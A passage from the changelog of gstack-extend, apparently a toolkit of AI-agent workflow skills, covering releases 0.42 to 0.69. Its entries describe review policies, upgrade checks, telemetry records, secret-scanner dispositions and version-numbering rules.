- Existing setups keep working. Packing collisions now follow collision-contract/v1; shared docs packing uses the CLAUDE.md marker.

## [0.69.1] - 2026-11-06

### Fixed

- review-and-prep clarifies specialist dispatch receipt outcomes. Specialist dispatch contracts match upstream review.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups keep working. Specialist dispatch now follows the upstream review contracts.

## [0.69.0] - 2026-11-06

### Added

- review-and-prep accepts an opt-in first-cycle review overlap.

### Fixed

- Overlap receipts and measurement evidence are clarified. Overlap usage evidence fields are corrected.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups keep working. First-cycle review overlap applies only when you set it.

## [0.68.0] - 2026-11-05

### Added

- review-and-prep accepts an opt-in review policy value, documentation-scope=contracts.

### Fixed

- The bounded documentation audit collects the committed changes, splits renames, and binds the re-audit to that delta. It settles VERSION, relative links, and the re-audit statement.
- Repository strings stay out of the shell. The audit data is written to a file, and ship-and-land can load that audit.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups keep working. documentation-scope=contracts applies only when you set it. Bounded documentation audits run after the upgrade follow the corrected procedure.
- Do not enable documentation-scope=contracts yet. It stays barred until the deferred hardening is fixed; see "Harden the bounded documentation audit before enabling it" in [docs/roadmap-future.md](docs/roadmap-future.md).

## [0.67.0] - 2026-11-05

### Added

- Review-run workflow metrics now record token usage read from that run's session logs. docs/telemetry.md describes how sessions are discovered and how usage is recorded, and the workflow-metrics schema documents the same record.
- When session discovery is incomplete, that failure is kept and usage is not attributed to the run. Usage that cannot be attributed with certainty stays uncertain, and each capture is bounded.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups keep working. Review runs behave as before, and token usage appears only in workflow metrics written after the upgrade. Read docs/telemetry.md for the record layout.

## [0.66.0] - 2026-11-04

### Added

- Local stage-run telemetry now records the requested model and the requested effort. docs/telemetry.md describes how those values are detected and the fallback that applies, and the stage-runs schema documents the same record.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups keep working. Skill sessions behave as before, and the new values appear only in local stage-run telemetry written after the upgrade. Read docs/telemetry.md for the record layout.

## [0.65.0] - 2026-11-04

### Added

- Eight more skills run `bin/update-check` at start and follow the shared upgrade flow: `/implement`, `/review-and-prep`, `/ship-and-land`, `/project-spec`, `/plan-track`, `/autoplan-lean`, `/docs-ship` and `/gstack-extend-init`. `/roadmap`, `/pair-review`, `/full-review` and `/gstack-extend-upgrade` already did, so all twelve installed skills now carry the flow.
- The shared upgrade flow has a spawned branch, chosen when `GSTACK_SESSION_KIND` is `spawned` or `unattended` in the environment. It asks nothing, never runs `bin/update-run` even under `auto_upgrade=true`, writes no snooze or config state, and puts one line in the run's final message naming the newer version. `/plan-track` always follows this branch because it asks no questions and installs nothing; without a managed install it says nothing about updates. The skill text enforces this, the harness does not.
- The shared flow names `UPGRADE_SKIPPED spawned-session` as the skill's own guard output, not `bin/update-run` output and not a failed upgrade. `docs/installation.md` has a new "Update checks" section that documents the flow and the caller contract, including that `bin/update-check`, which this release does not change, keeps its own state (cache, the just-upgraded marker, snooze) in every session kind.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups do not all keep working unchanged. A caller that launches stage skills without a person and leaves `GSTACK_SESSION_KIND` unset now takes the interactive branch of the flow in the eight stages above: a stage can show the upgrade question at its start, and with `auto_upgrade=true` it can run `bin/update-run` and upgrade the installed checkout while other stages are using it. Interactive use is unchanged apart from those eight stages now running the check.
- To keep unattended stages from asking or upgrading, set `GSTACK_SESSION_KIND=spawned` (or `unattended`) in the environment of every launched session. The same variable makes `/roadmap`, `/pair-review`, `/full-review` and `/gstack-extend-upgrade` skip the upgrade, so upgrade through `/gstack-extend-upgrade` in an interactive session or run `bin/update-run` directly. A caller that must never upgrade should also deny `bin/update-run` in its own permission layer, since skill text is not enforcement. `update_check=false` in the config silences the check.
- See [Update checks](docs/installation.md#update-checks).

## [0.64.0] - 2026-11-04

### Added

- `pregate-deps` scans a repository's Python imports and writes or checks `.gstack/pregate.json` dependency entries for modules under `src/` or other `--root` directories.

### Fixed

- Replacing `.gstack/pregate.json` keeps the file's existing permissions.
- Generated dependency entries keep the rest of the dependency policy and stay inside the declared source roots.

### Upgrade notes

- Upgrade with `bin/update-run`. Existing setups keep working without new configuration.

## [0.63.3] - 2026-11-04

### Changed

- Repository working rules now clarify recovery and handoff boundaries.

### Upgrade notes

- Upgrade with `bin/update-run`. Existing setups keep working without new configuration.

## [0.63.2] - 2026-11-04

### Added

- Telemetry records paused and resumed runs as blocked segments.

### Changed

- Work that continues after a pause restarts telemetry on every continuation, and `docs/telemetry.md` corrects the `duration_s` note for paused segments.

### Fixed

- Status checks stay paired within a bound, and metrics corrections remain in their segment.
- Segment restarts apply to telemetry and a single start, so other scopes are left unchanged.

### Upgrade notes

- Upgrade with `bin/update-run`. Existing setups keep working without new configuration.

## [0.63.1] - 2026-11-03

### Changed

- `docs/upstream-check.md` and `docs/roadmap-future.md` now describe the upstream qualification for gstack 1.94.39.0.

### Fixed

- `review-and-prep`, autoplan-lean, and `upstream-check` use upstream anchors requalified against gstack 1.94.39.0.

### Upgrade notes

- Upgrade with `bin/update-run`. Existing setups keep working without new configuration.

## [0.63.0] - 2026-11-03

### Added

- `review-and-prep` can run an opt-in folded specialist review cycle.
- `docs/acceptance/review-fold.md` describes when that cycle runs and how its evidence is recorded.

### Changed

- `docs/delegated-review.md`, `docs/upstream-check.md`, and `docs/workflow-handoffs.md` describe fold-policy compatibility, sampling, and how a folded review is reported.

### Fixed

- Folded review evidence and host resolution now identify the host that ran the folded cycle.

### Upgrade notes

- Upgrade with `bin/update-run`. Folded specialist review is opt-in, and existing setups keep working without new configuration.

## [0.62.0] - 2026-11-03

### Added

- `review-and-prep` can send the review to a caller-configured delegate through `bin/review-delegate`.
- `docs/delegated-review.md` describes how to configure a review delegate and how a delegated review is reported.

### Changed

- Workflow metrics now record delegated reviews, including their token reporting.
- `docs/telemetry.md`, `docs/workflow-metrics.schema.json`, `docs/upstream-check.md`, and `docs/workflow-handoffs.md` describe that reporting.

### Fixed

- A delegate reply counts only when it matches the complete reply contract.
- Incomplete delegated finding counts do not count as a finished review.

### Upgrade notes

- Upgrade with `bin/update-run`. A review delegate is optional, and existing setups keep working without new configuration.

## [0.61.0] - 2026-11-02

### Added

- Workflow metrics now attribute review findings to the source parts they came from.
- `docs/telemetry.md` and `docs/workflow-metrics.schema.json` describe that attribution.

### Upgrade notes

- Upgrade with `bin/update-run`. No configuration changes are needed.

## [0.60.3] - 2026-11-02

### Fixed

- Outside review's prompt for a review that reports no findings now matches the wording the validator accepts. Before this, the prompt and the validator disagreed on that case.
- `docs/outside-review.md` states the aligned no-findings prompt.

### Upgrade notes

- Upgrade with `bin/update-run`. No configuration changes are needed.

## [0.60.2] - 2026-11-02

### Fixed

- `bin/secret-dispositions` now accepts the `line N` location that installed gstack's secrets check writes for a Python or Dart file it reads whole, so a reviewed MEDIUM false positive on an added line of such a file can be satisfied by its recorded disposition again. Before this, any such finding read `unrecognized upstream finding line` and no approval could match it.
- A `line N` finding is accepted only when N is one of the file's added lines and the source line matches exactly; a finding on any other line, an `engine.` finding included, cannot be satisfied even when its path, rule and line hash match. `added line N` keeps its old meaning for every other file, HIGH findings stay unapprovable, and the disposition format is unchanged.
- `docs/secret-dispositions.md` states both location forms, which files take which, and what `added_line` means for each.
- A test fixture in `tests/skill-protocols-implement.test.ts` restores the completion receipt it deletes, so its cleanup no longer probes a stale process group and fails a full run under load.

### Added

- `upstream-check` anchors the rendered finding-location grammar in installed gstack's `lib/pregate/checks/secrets.ts` (`secret-dispositions.location.1` and `.2`, qualified at 1.92.55.0), so the next upstream change to it reports `DRIFT` before a release stops on it. The check stays advisory and writes nothing.

### Upgrade notes

- Upgrade with `bin/update-run`. No configuration or disposition changes are needed.

## [0.60.1] - 2026-11-01

### Changed

An edit to a skill file now selects far less test work, on the runs that still select. `tests/setup-hosts.test.ts` no longer runs for a skill edit, and `tests/telemetry.test.ts` runs only for `skills/full-review.md`, the canonical source of the telemetry blocks those tests execute. The rules in those suites that read real skill text moved, with their assertions unchanged, to the new `tests/skill-content.test.ts` (19 tests), which every skill edit selects.

- Measured with one sample per cell on a shared machine: an edit to `skills/roadmap.md` went from 583.6 s to 143.7 s under `bun run test` and from 601.9 s to 156.1 s under the pregate; an edit to `skills/review-and-prep.md` went from 561.8 s to 126.1 s and from 547.4 s to 119.0 s. The method and the before and after selections are in `docs/acceptance/skill-test-selection.md`.
- This is not a pipeline saving. A review's external full-suite run, a narrowed pregate's preflight-only run and the release's single `EVALS_ALL=1 bun run test` are unchanged.
- A skill edit that breaks an installer or telemetry test using a real skill as fixture input is now caught on a `setup` or `bin/` change or a full run, not by that edit's selection.
- `tests/touchfiles.test.ts` adds skill-only selection checks, including a lint that stops skill-path literals returning to those two suites, because the pregate also selects tests from paths it finds in their source.

### Fixed

- The `--policy-from head` rule could not be followed by a pull request that removes or renames a pregate lane, or drops a test edge from one, because the installed pregate refuses that head policy with `PREGATE_HEAD_POLICY_LOOSENS`. `CLAUDE.md` and `/review-and-prep` now state the exception: such a pull request runs on the base policy and records the reason, the lane-gap probe and `gstack-pregate validate`. Its review records `pregate-narrowing: inactive — head policy` and runs the full pregate.

### Upgrade notes

- Upgrade with `bin/update-run`, which runs `setup`, so the installed `review-and-prep` skill carries the exception.

## [0.60.0] - 2026-11-01

### Changed

`/review-and-prep` under `full-suite=external` no longer reruns tests that an accepted pass already covered. There is no new policy key or value: a caller already sending `full-suite=external` gets this after upgrading.

- After an accepted `pass` for the final head and tree, the review checks whether the attested command covers every test the diff selects. If it does, and the attested log is readable and shows tests actually ran, the pregate runs its six preflight checks only, recorded under the ledger label `pregate-preflight`.
- Anything less runs the pregate as today, and the receipt says why: partial or unknown coverage, an unmapped file, a remote obligation, head policy, a pending final-gate repair, or a change in the upstream text this relies on. Narrowing is all-or-nothing, because the installed pregate has no per-lane run.
- The receipt adds a `pregate-narrowing:` status and one `Pregate lane not run:` line per lane, naming the attestation row, head and tree.
- `bin/upstream-check` tracks nine more upstream anchors (55 checks, was 45).

An attested pass still never becomes a `tests` ledger record, and the preflight run grants no test credit. `/ship-and-land`'s test gate is unchanged, so a narrowed head takes its `FULL` path and runs the gate at ship: the saving is real for a caller that lands through its own gate and moves the run for one that lands through `/ship-and-land`. The before figures are one unpaired observation, and the "after" wall times stay `unknown` until a real run.

### Upgrade notes

- Upgrade with `bin/update-run`, which runs `setup`, so the installed `review-and-prep` skill carries the section.
- To check the loaded copy: `grep -F 'Narrow the pregate after an accepted pass' "<installed skill dir>/SKILL.md"` (exit 0 means supported). A copy without it runs the pregate as today, with the same policy line.
- To get the saving, attest a command that covers what the diff selects and supply a log readable on the reviewing machine.

## [0.59.0] - 2026-11-01

### Added

`/review-and-prep` accepts one more optional `Review policy:` value.

- `test-gaps=record`: a test-gap finding with no demonstrated defect (for example an untested state-matrix cell) is recorded in TODOS for the next Track that touches its files instead of getting a test written in the same invocation. The finding keeps its upstream severity, a reproduced defect still gets its regression test, and the coverage audit that `/review-and-prep` runs follows the same rule. A gap with no usable path, or whose test an approved plan item requires, is not recorded and takes today's handling. It applies only while the installed `/review` and coverage audit text matches the anchors in `bin/upstream-check`; otherwise the review writes tests as today and the receipt records `test-gaps: inactive`. Before sending it, check the loaded copy: `grep -F 'test-gaps=record' "<installed skill dir>/SKILL.md"` (exit 0 means supported).
- `/roadmap` places a recorded gap as a small task on the first Track whose `_touches:` cover its files, or defers it to Future with a trigger until one does. A recorded gap never creates a Track on its own.

### Upgrade notes

- Upgrade with `bin/update-run`, which runs `setup`, so the installed `review-and-prep` and `roadmap` skills carry the value.
- Older installations: an installation without the value reads the whole line as `none supplied`, and an older handoff parser holds a returned policy that carries it as `policy-malformed`. A caller omits the value when its check fails and keeps its other keys. Omitted, every default is unchanged. The value waives no gate and does not authorize a continuation.

## [0.58.0] - 2026-11-01

### Changed

- **Incompatible:** the skill `/plan-card` is now `/plan-track`, the roadmap's word for one PR of work. A skill name is a stable surface, so a caller that launches `/plan-card` by name must change. The skill's behavior is unchanged: its inputs (`CARD_FILE` included), its `Verify command:` label and its `stage: plan` line stay as they were. Only the strings built from its name move: the fallback plan directory is now `~/scratch/gstack-plan-track/`, and its telemetry rows use `extend:plan-track`.

### Upgrade notes

- Upgrade with `bin/update-run`, which runs `setup`, then invoke `/plan-track`. `setup` installs `plan-track` and removes a `plan-card` install this checkout owns. It leaves alone a `plan-card` directory it does not own.
- On a host `setup` does not manage, remove the old `<host-skills-dir>/plan-card` link by hand and link `plan-track` as `docs/installation.md` shows under "Hosts setup does not manage".

## [0.57.0] - 2026-10-31

### Added

- `/plan-card` turns one approved card into a plan for `/implement` in a single session that works alone, with no review pipeline, subagents or outside voices. It is for small, well-specified cards. `/autoplan-lean` is unchanged and stays the default, because two blind comparisons scored this approach's risk handling lower; `docs/designs/workflow-efficiency-program.md` records them.
- Its inputs are fields in the invocation prompt: `CARD_FILE` (required), `PLAN_FILE`, `VERIFY_COMMAND`, `FORK_LIST` and `NOTES`. The plan uses `/autoplan-lean`'s `Verify command:` label with the same meaning. A finished run prints an `/implement` prompt; a run that stops prints none. Every run ends with the `stage-handoff/v1` line, which uses `stage: plan` for both planning skills, so the line alone does not say which one ran. `docs/workflow-handoffs.md` documents it.
- `docs/installation.md` says how to link `/plan-card` into a host that `setup` does not manage.

### Upgrade notes

- Upgrade with `bin/update-run`, which runs `setup`, so `/plan-card` is installed and carries telemetry like the other skills. After a hand `git pull` without `setup`, the skill is absent until `setup` runs. The telemetry doctor now expects twelve skills.
- No installed agent has run `/plan-card` yet: its tests check the skill's text, so its plans are unproven until first use.

## [0.56.0] - 2026-10-31

### Added

- `/autoplan-lean`, `/implement` and `/review-and-prep` end with one trailing line after their handoff: `Stage handoff: stage-handoff/v1; stage: …; next: …; status: …; head: …; plan-sha256: …`, so an orchestrator can read a stage's outcome from one line. It is additive: the existing handoff grammars, the `Run /<skill>` line and the Coverage counts keep their bytes, and the line never changes a handoff's outcome. A malformed line is ignored, older producers do not print it, and the external-gate pause prints none because its pause line stays last. `docs/workflow-handoffs.md` documents the fields.

### Changed

- The five stage skills, `/full-review`, `/pair-review`, `/roadmap` and `bin/lib/session-paths.sh` resolve their state paths with `${GSTACK_STATE_ROOT:-${GSTACK_HOME:-$HOME/.gstack}}`, so a caller can move them by setting one variable. With neither set the paths are as before. Setting `GSTACK_HOME` moves all upstream state for the stage (configuration, analytics, learnings, review logs), not only these files; see `## State root` in `docs/workflow-handoffs.md`.
- The start and finish telemetry blocks in all eleven skills are now a short call to a helper, `bin/lib/telemetry-call.sh`, saving 1,612 bytes per skill. State, tier gating, run identity, rows and the `provenance` gate behave as before. `setup` installs the helper at `$HOME/.gstack-extend/bin/telemetry-call` after checking the destination path, and the telemetry doctor reports a missing helper.
- `autoplan-lean check --message` now requires a well-formed stage line after the closing fence, bound to the checked plan and head. A message without the line fails this check.

### Upgrade notes

- Upgrade with `bin/update-run`, which runs `setup`. After a hand `git pull` without `setup`, skills skip telemetry until `setup` runs; the debug line and the doctor report it.
- A caller that parses the end of a stage's final message must tolerate the new trailing line.

## [0.55.0] - 2026-10-31

### Added

`/review-and-prep` accepts two new optional `Review policy:` values.

- `repair-review=behavior-changing`: a repair that changes no behavior (a docstring or comment, a rename of a name nothing outside the change reads, unreachable code, a redundant handler) opens no further review cycle. Targeted lanes and the single final suite cover it, and only behavior-changing repairs feed the next `in-cap=delta` cycle. A repair that cannot be classified counts as behavior-changing. It applies only while the installed `/review` Fix-First text matches byte for byte; otherwise the review runs today's behavior and the receipt records `repair-review: inactive`. Before sending it, check the loaded copy: `grep -F 'repair-review=behavior-changing' "<installed skill dir>/SKILL.md"` (exit 0 means supported).
- `repair-cycles=light`: a delta repair cycle makes no outside call and skips the Red Team; the native adversarial pass and force-included specialists still run, and cycle 1 and every full-scope or inactive cycle run as today. It needs no `review_default` config and is independent of the first value. Before sending it, check the loaded copy: `grep -F 'repair-cycles=light' "<installed skill dir>/SKILL.md"` (exit 0 means supported).

Older installations: an installation without a value reads the whole line as `none supplied`, and an older handoff parser holds a returned policy that carries it as `policy-malformed`. A caller omits a value whose check fails and keeps its other keys. Omitted, every default is unchanged. Neither value waives a gate or authorizes a continuation.

### Upgrade notes

- **Not yet proven.** No installed agent has run either value, and no saving has been measured. `docs/acceptance/review-fix-policy.md` records the "after" fields as unknown until an opted-in run fills them.

## [0.54.1] - 2026-10-31

### Fixed

- **Outside review reads a severity label with a qualifier.** A complete response that labeled a finding `[P3, advisory]` used to fail the severity parser, stay uncredited and block with `GATE: MISSING COVERAGE`. Recovery now reads that label as its one severity for the classifier, keeps the qualifier and every finding, and leaves the saved response unchanged. The upstream validator still owns severity.
- **A label that could name two severities stays unread.** `[P1, P2]`, `[P1/P2]` and a qualifier holding a standalone `critical`, `high`, `medium` or `low`, including one beside a dangling hyphen such as `[P3, risk -high]`, are not rewritten. Hyphen compounds such as `[P3, low-risk]` are read. Quoted forms in fences, code spans, blockquotes and table cells are left alone.

### Upgrade notes

- **Exit codes move for these responses only.** From `bin/outside-review`, `[P3, advisory]` goes from exit 4 to exit 0 and `[P1, blocking]` from exit 4 to exit 3. P2 and P3 findings still need adjudication. `[P2, high confidence]` stays uncredited by design.

## [0.54.0] - 2026-10-31

### Added

- **`/review-and-prep` can hand the full suite to its caller.** With `full-suite=external` on the `Review policy:` line, the skill freezes the final content after the documentation audit, runs the pregate's preflight stage and ends its turn with an `External gate: external-gate/v1` line, leaving the PR unready. The caller runs its own command and resumes with an `External gate result:` line, accepted only from the invocation prompt. A result whose head or tree differs from the live checkout, or that arrives on a dirty checkout, is never reused.
- **`parent-io=lean` keeps the parent's waits quiet.** While a run it started is live, the parent session only makes blocking waits, with no status or log reads, and it reads several files or diffs in one call. Outcomes and gates do not change.

### Upgrade notes

- **Both values are opt-in.** A policy line without them behaves as before. An install that lacks a value reads the whole line as none supplied, so check first with `grep -F '<key>=<value>'` against the installed skill, and omit a value that fails while keeping the other keys.
- **A pass is caller-attested, not observed.** The receipt says so, and `/ship-and-land` does not accept it: its own test gate still applies, so a repository whose main command is the whole suite runs it again at ship.
- **New handoff section.** `docs/workflow-handoffs.md` gains H-F for the pause and result lines. A consumer without H-F holds on a pause, and an older H-E parser reads a prompt carrying either value as `policy-malformed`.
- **Not yet proven.** No installed agent has paused or resumed, and no saving has been measured. `docs/acceptance/external-gate.md` records the costs as unknown.

## [0.53.0] - 2026-10-30

### Changed

- **`/docs-ship` can now merge.** At `PASS` it asks whether to merge the verified head and merges only on the user's explicit, unconditional answer for that PR, head and method. With no way to ask, it stops with the merge command, as before.
- **Merge attempts report their outcome.** A separate `Docs ship merge:` line follows the `docs-ship/v1` line, and it says `merged` only when the PR's head is the approved one.

### Upgrade notes

- **Result line position.** After a merge question, the `docs-ship/v1` line is no longer the last line of the final message. A reader that matches the line still works; a reader that takes the last line can miss it. A run that does not ask still ends on it.
- **Callers whose questions are answered by anything but the user.** A caller with a question tool and no session marker moves from never merging to possibly merging. Set `GSTACK_SESSION_KIND=spawned` or ask for no questions. A caller that must never merge should deny `gh pr merge` in its own permission layer, because skill text is not enforcement. See the Merge question section of `docs/docs-ship.md`.

## [0.52.0] - 2026-10-26

### Added

- **Finish a targeted implement check before the turn ends.** `/implement` runs the check it chose, waits only until that check's own deadline, and does not end the turn while the check is still running. Stop, watchdog, and recovery apply to that owned check. A lost wrapper, a reused id, or a cleanup that did not finish stays incomplete.

- **Deferred and blocked counts are always printed, including zero.** An older handoff that omits the counts still reads. The rows stay authoritative.

### Changed

- **`/autoplan-lean`, `/docs-ship`, and `/gstack-extend-init` have left beta.** README, the skill pages, and the routing note mark them New. Their workflows are unchanged.

## [0.51.1] - 2026-10-26

### Fixed

- **Keep a full review usable after its probes reproduce defects.** When `/review-and-prep` finishes a full first cycle and those probes reproduce defects, a later fix review that matches the cycle can use that result. A reviewer or probe that was unavailable, blocked, inconclusive, or never run stays incomplete. The existing repair-only checks on author, tree, count, and anchor stay as they are.

### Changed

- **The follow-ups from that repair are on the roadmap.** They are recorded in `docs/roadmap-future.md` with a revisit condition, and `docs/ROADMAP.md` counts 53 Future items.

## [0.51.0] - 2026-10-26

### Added

- **See where `/review-and-prep` and `/ship-and-land` actually spent their time.** Both wrappers record a local workflow span at each boundary they already own: the run, each phase they execute, review voices, fixes, and waits. The recorder stamps UTC wall time when the record is written. A disabled, unavailable, or unconfirmed recorder does not change the workflow, and a span never authorizes readiness, landing, or another Greptile run. Fixtures do not prove live host timing; that check stays on the first real wrapper runs after this release.

- **Read untimed work as unknown.** A reader pairs a decision with the step that has the same id and phase. A `RUN` decision with no matching interval adds to that phase's unknown duration and shows unrecorded work, with a null duration. Ledgers written before this release can show that count; stored rows, the schema, the enums, and the envelope stay as they are. A `tests` decision may pair with the enclosing pregate interval. A decision that names the run step does not pair.

### Changed

- **Shared test stores keep both guard policies.** When the upstream and extension state roots are the same directory, the real-store guard retains both policies. A smoke run publishes destinations only after its prerequisites pass. An enabled capture that fails stays unavailable rather than skipped, and a missing interval boundary stays missing.

### Fixed

- **The roadmap Future count matches the retained entries.** After the current base merge, `docs/ROADMAP.md` reports 52 Future items, including the Track 31A follow-up.

## [0.50.0] - 2026-10-25

### Added

- **Opt in to one tests-or-docs repair when the final test gate fails.** Put `final-gate-repair=tests-docs` on a `Review policy:` line. `/review-and-prep` can then repair that failure when every changed path is tests or docs, rerun the failed tests, run one native adversarial pass, and rerun the gate once. A source change, a repair that hides a real failure, or a second failure returns to the existing review path and records which step stopped it. The receipt records a successful repair. The light review default does not enable the key. An install that does not recognize the key treats the whole policy line as unset, so check for the key before sending it.

- **Record the full-review baseline a later repair-only continuation reads.** When cycle 1 finishes a full review, `/review-and-prep` writes that baseline from the review itself, before any fix. A missing baseline keeps a stopped draft held, including when the stopped receipt says nothing is unresolved. `/ship-and-land` still will not ship that draft.

### Changed

- **The upstream drift check skips the new capability grep.** `bin/upstream-check` treats this skill's lookup for `final-gate-repair=tests-docs` as a check of its own copy, not as installed upstream text.

## [0.49.0] - 2026-10-25

### Added

- **Check an installed gstack for drift before a stage depends on it.** `bin/upstream-check --gstack-root <absolute-install-root>` reads the installed upstream and reports `OK` or `DRIFT` for each contract the wrappers rely on: source anchors, helper exports, the classifier goldens and the lean reviewer criteria. Each drift line names the effect on the affected stage and the fix. The report starts with a versioned line, prints the checked upstream and extension versions, and ends with a `RESULT` line. Exit 0 means every check is OK, 4 means drift or a missing or malformed input, 2 is a usage error and 1 is an internal failure. The check is advisory, read-only and caller-controlled: nothing runs it automatically, and it does not pin, hold or upgrade anything. It supports both the nested and sibling skill layouts and bounds every file read and child process. Supported layouts, the trust boundary, the exit table and the measured startup profile are in [docs/upstream-check.md](docs/upstream-check.md).

### Changed

- **The outside-review adapter and the checker share one list of upstream modules.** The adapter now takes its import list from a single exported constant, so the checker covers exactly what the adapter loads. Adapter behavior is unchanged.

## [0.48.0] - 2026-10-25

### Changed

- **gstack-extend's own versions now use three parts.** This is the first release cut from a base that contains the versioning marker, so it is a 0.x minor with patch 0 whatever the change type, including released documentation. Padded equality treats a missing part as zero (`0.47.0 == 0.47.0.0`). Historical tags and records stay as they are. Consumer projects keep their own version schemes and init defaults. Rollback to a four-part tag pauses update checks first. Migration and recovery guidance is in [Version numbers](docs/installation.md#version-numbers).

### Added

- **Workflow efficiency is a selected priority outside the 1.0 gates.** SPEC P1 asks for bounded, measured stage wall time and model usage, and it does not add a checkpoint. The roadmap schedules timing and upstream drift checks, test savings, telemetry, bounded audits, review concurrency, docs-only and release-only paths, planning artifacts, then supporting contracts, both-host acceptance, and a final assessment. O1–O5, the audience, the target, and the release policy are unchanged. No Acceptance entry is added.

## [0.47.0.0] - 2026-10-24

### Added

- **A release of this repo is rejected when its version is out of order.** The test suite fails a VERSION that is malformed, has a leading zero, sits below a merged tag, matches another tag once a missing part is treated as zero, or changes without rising above the base version. Four parts stay required until a release is cut from a base that contains the versioning marker. The first three-part release has to be the next unused 0.x minor, with patch 0.

### Changed

- **This project's own version can move to three parts, and this release stays four-part.** `0.47.0.0` is a compatible addition under the current policy. The owner confirmed that policy during this ship, so later releases use it. The first three-part cutover is a later 0.x minor (`0.48.0`, because `0.47.0` is the same number as this release). Historical tags stay as they are. Consumer projects keep their own version schemes. Rollback to a four-part tag pauses update checks first, so the restored checker does not fast-forward the checkout back to the newer release. Cutover steps and that rollback are in the versioning and installation docs.
- **Stage-runs v2 readers already accept a three-part producer version.** The telemetry doc points at the qualification record. A real published-tag upgrade is still pending.

### Fixed

- **An update check no longer crashes on a remote version such as `0.08.0`.** Leading-zero, malformed, and padded-equal remote versions stay silent instead of raising a Bash octal error. The release workflow rejects the same VERSION, names the format and the fix, keeps the changelog extractor's error, and prints the `gh release edit` command when it has to publish generated notes.

## [0.46.0.0] - 2026-10-23

### Added

- **See which tests a change runs.** When the diff selects a subset, `bun run test` prints each file it ran and each it skipped, with the reason. A run of every file prints that reason once, and the JSON report still lists each file. Set `TEST_SELECTION_OUT` to write the report. A command that names test files is still compared with the diff, so a file the diff would have run and the command left out is recorded as skipped, not as passed.

### Changed

- **A change to one skill no longer runs every skill's protocol tests.** It runs that skill's suite and the shared rules. A release commit that only bumps the version in `package.json`, `VERSION`, and `CHANGELOG.md` runs the release checks. Changing a dependency, a script, or any other `package.json` field still runs the whole suite.
- **Pregate's test lanes stay on the same map.** `bun scripts/sync-pregate-deps.ts` rewrites those lanes from the manual test dependencies, and `--check` fails without writing when the committed copy is stale.

## [0.45.0.0] - 2026-10-23

### Added

- **Ship a docs-only pull request with `/docs-ship`.** One session classifies the change, checks claims, writing rules, links and the tests that read those files, writes the version bump the release policy asks for, and records a receipt. It stops at the merge gate and does not merge. `/roadmap` and `/project-spec` send their documentation commits here. The skill is beta. `bin/docs-ship` needs Bun 1.3.3 or newer.

### Changed

- **`/review-and-prep` and `/ship-and-land` share that docs-only classification and ignore `docs-ship:docs` opt-ins.** Skill, prompt and agent-instruction edits stay implementation changes on those paths.

## [0.44.0.0] - 2026-10-23

### Added

- **Reuse a user-approved secret-scanner false positive during review and ship.** Commit a disposition tied to the exact path, rule and line hash after approval in the session. `/review-and-prep` and `/ship-and-land` can satisfy the secrets gate when every blocking finding matches, while retaining the raw failure and listing the dispositions in a separate receipt. HIGH findings and unapproved findings still block; changed or missing lines are reported as stale.
- **Inspect dispositions without changing approvals or scanner evidence.** `bin/secret-dispositions` validates the committed file against current upstream pregate evidence and reports matches, stale entries and remaining blockers.

## [0.43.0.0] - 2026-10-23

### Added

- **`/autoplan-lean`'s outside reviews now count.** Outside voices are given the exact format upstream's validator reads: a `[High]`-style severity at the start of each finding line, a `NO_FINDINGS: none` line when there is nothing to report, and a final `Recommendation: … because …` line. Before, replies that marked severity in bold, as in `**High.**`, were discarded as unverified. In the first real run, all three outside reviews were lost that way.

- **The reviewed plan stays inside a budget set by its card.** The plan proper may hold at most 1.5 × the source's plan proper plus 4096 bytes, and `prompt` and `seal` refuse anything larger.
  - `autoplan-lean budget` checks the plan before the approval gate.
  - `--over-budget "<reason>"` lets an approved overrun through and records the reason.
  - `seal` now reports the plan's size against the source's.

- **A phase's two review voices run at the same time.** The outside voice starts in the background while the native voice runs, and the phase review still waits for both. A native retry archives only the native output (`archive-phase --voice native`), so a finished outside result is kept.

- **Upstream skill text is read section by section.**
  - `autoplan-lean outline` lists each section of a skill file with its line range.
  - It marks sections autoplan already handles (`skip`), subsections under a skipped heading (`skip-parent`), and the generic preamble every skill repeats (`shared`).
  - It reads installed skills through their symlinks, and gives a file with no headings one readable range.

- **The CEO spec loop stops on unchanged input.** `proper --previous` prints `CHANGED_LINES`. A round whose amendments changed no requirement, criterion, task or settlement does not launch another review.

### Changed

- **Each settlement has an ID and appears once.**
  - An `## Accepted decisions` bullet reads `- [phase] d<N>: <decision>`, with at most 200 characters after the ID; rationale and evidence go to the review record.
  - Reviewer prompts carry settlements once, inside the plan, instead of repeating them as a list.
  - Each task cites the acceptance criteria and `d<N>` it implements, plus the check that proves it, and `seal` refuses a task citing an ID that no settlement carries.
  - A revise rerun from the final gate reopens the settlements, and the tasks citing them, of every phase it reruns.
  - Prompt-size rows are now `v: 2` and record the budget and each prompt's ratio to the CEO prompt.

- **Plans reviewed by 0.40 or 0.41 need settlement IDs before another review.**
  - `prompt` and `seal` refuse an `## Accepted decisions` bullet with no `d<N>:` ID or longer than 200 characters (`SETTLEMENTS_INVALID`), and refuse a variant decisions or tasks heading (`SECTION_HEADING_INVALID`).
  - To review such a plan again, add an ID to each bullet and cut it to its decision line, or rerun from the original card in `restore.md`.
  - The sealed plan shape that external callers check is unchanged.

## [0.42.0.0] - 2026-10-23

### Added

- **You can opt hand-launched reviews into lighter repair cycles.** Set `review_default` to `light`. The first cycle is still a full review. Later cycles review only the repair: no outside call, and Red Team does not run. The documentation audit and the full test suite still run at the end. A review policy you pass in the prompt overrides this setting. Until you opt in, reviews stay on the standard path.

- **A single recommended, reversible fix-scope choice can proceed without waiting.** The receipt lists each one as `Auto-chosen (veto by replying on this PR): ...`. Reply on the PR to choose another offered option, or to hold. Questions about scope, spend, security, required testing, Greptile, CI, or a stopped review still wait for you.

- **A review shows elapsed time and stops when the provider keeps failing.** Status lines count wall-clock time from the start. After three provider failures, or 15 minutes of them, preparation stops, says why, and tells you how to resume. It does not mark the PR ready.

- **On a host that limits how long a subagent wait can block, a timed-out reviewer is still running.** The workflow does not start a second copy of that reviewer. Red Team runs on the first cycle only.

### Changed

